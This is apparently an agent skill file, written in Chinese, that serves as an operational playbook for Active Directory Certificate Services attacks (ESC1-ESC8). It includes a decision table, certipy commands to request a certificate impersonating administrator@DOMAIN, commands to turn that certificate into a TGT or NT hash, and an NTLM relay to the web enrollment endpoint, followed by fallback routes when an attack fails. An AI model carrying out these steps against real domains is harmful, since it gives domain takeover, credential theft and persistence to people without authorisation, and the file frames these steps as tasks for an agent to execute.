---
name: rift-adcs
description: ADCS 证书攻击：证书模板枚举、ESC1-ESC8 判定、证书申请与利用。域内存在证书服务、可枚举模板或 Web 注册端点时。不用：Kerberos 票据伪造、ACL 滥用。
metadata:
  author: wzzbl
  parent: rift-ad
  tags: [rift, leaf, rift-ad]
  keys: ["ADCS", "ESC1", "ESC8", "证书模板", "certipy", "PKI"]
---

# rift-adcs · ADCS 证书攻击

证书模板枚举、ESC1-ESC8 判定、证书申请与利用。

**父技能**：`rift-ad`　｜　**关键词**：ADCS、ESC1、ESC8、证书模板、certipy、PKI

## 作业四步

1. **定位** —— 先枚举 CA 与模板：可注册对象、SAN 可控性、注册代理、Web 端点。
2. **最小动作** —— 按 ESC 编号逐个判定：哪个模板允许哪类主体写什么字段；命中即给最小申请请求。
3. **判定** —— 交模板名 + ESC 类型 + 申请命令 + 拿到的证书怎么用（认证/持久化）。
4. **换路** —— 主路两三次没有增量就换入口：换工具 / 换参数 / 换编码 / 换面；把排除项写进结论。

## 决策表

| 模板属性 | 对应 ESC | 前提 |
| --- | --- | --- |
| 允许申请人指定 SAN（UPN/DNS） | ESC1 | 低权账号可注册 |
| 无需审批即可注册 | ESC1/ESC3 | 模板 `Enroll` 权限对 `Domain Users` 开放 |
| 允许注册代理 | ESC3 | 可拿"证书请求代理"证书 |
| 模板 ACL 可写 | ESC4 | 对模板对象有写权限 |
| CA 允许 `EDITF_ATTRIBUTESUBJECTALTNAME2` | ESC6 | CA 配置可读 |
| NTLM 可中继到 HTTP 注册端点 | ESC8 | Web 注册服务开放 |
| CA 私钥可导出/可访问 | ESC7 | `ManageCA` / `ManageCertificates` |
| 任意用户可请求任意模板 | ESC2 | 模板 `Any Purpose` |

## 最小可执行串

```bash
# 枚举 CA 与模板
certipy find -u USER@DOMAIN -p PASSWORD -dc-ip DC -vulnerable -stdout

# ESC1：指定 SAN 申请证书
certipy req -u USER@DOMAIN -p PASSWORD -ca CA -template TEMPLATE -upn administrator@DOMAIN -dc-ip DC

# 用证书取 TGT / NT hash
certipy auth -pfx administrator.pfx -dc-ip DC

# ESC8：中继到 Web 注册
certipy relay -target http://CA/certsrv/certfnsh.asp -ca CA -template DomainController
```

## 判据

- ESC1 `hit`：申请到的证书里 SAN 是目标账号，`certipy auth` 能取到该账号的 TGT
- `unverified`：模板枚举到但无注册权限 —— 记录模板名与 ACL
- 证书链校验/吊销检查可能导致取票失败，先看 `certipy auth` 的错误码
- 时间同步：Kerberos 依赖时间差 ≤ 5 分钟

## 失败分支

| 现象 | 下一步 |
| --- | --- |
| 模板不可见 | 用 `-vulnerable` 只列漏洞模板；再全量枚举比对 |
| 申请被审批拦 | 找审批人账号或 ESC3 代理链 |
| 取票报 `KDC_ERR_PADATA_TYPE_NOSUPP` | 证书缺 Smart Card Logon EKU，换模板 |
| Web 端点关闭 | 转 ESC4（改模板 ACL）或 ESC6 |

## 参数

| 占位符 | 含义 |
| --- | --- |
| `DOMAIN` | 域名（AD 域或根域） |
| `DC` | 域控地址 |
| `CA` | 证书颁发机构 |
| `TEMPLATE` | 证书模板 |
| `USER` | 账号 |

## 引用

正文只留决策与判据；细节按需 Read，不进常驻上下文。

- `references/esc.md`

## 交付

可执行产物 + 判据：命令/请求可复现，命中与假点各给一条。

当前:对象 / 结果 / 下一步
